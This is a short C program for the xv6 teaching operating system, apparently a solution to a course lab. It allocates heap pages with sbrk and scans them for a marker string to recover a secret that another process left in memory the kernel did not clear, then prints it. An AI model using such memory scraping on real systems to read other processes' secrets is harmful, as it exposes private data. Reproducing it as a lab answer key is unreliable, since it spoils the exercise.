#include "kernel/types.h"
#include "user/user.h"

int main()
{
    for (int try = 0; try < 5; try++) {
        // 记录当前堆位置
        char *before = sbrk(0);
        
        // 分配大量内存
        // 需要足够大来覆盖原本的 secret 数据段
        for (int i = 0; i < 96; i++) {  // 96页 ≈ 384KB
            sbrk(4096);
        }
        
        char *after = sbrk(0);
        
        // 在新分配的内存中搜索 "This may help." 标记
        for (char *p = before; p + 20 < after; p++) {
            // 查找标记字符串
            int found = 1;
            char *marker = "This may help.";
            for (int i = 0; i < 14; i++) {
                if (p[i] != marker[i]) {
                    found = 0;
                    break;
                }
            }
            
            if (found) {
                // 秘密在 p + 16
                char *secret = p + 16;
                
                // 验证秘密是否只包含字母数字
                int valid = 1;
                for (int i = 0; secret[i] != 0; i++) {
                    char c = secret[i];
                    if (!((c >= 'a' && c <= 'z') || 
                          (c >= 'A' && c <= 'Z') || 
                          (c >= '0' && c <= '9'))) {
                        valid = 0;
                        break;
                    }
                }
                
                if (valid && secret[0] != 0) {
                    printf("%s\n", secret);
                    exit(0);
                }
            }
        }
        
        // 释放内存
        sbrk(before - after);
    }
    
    exit(1);
}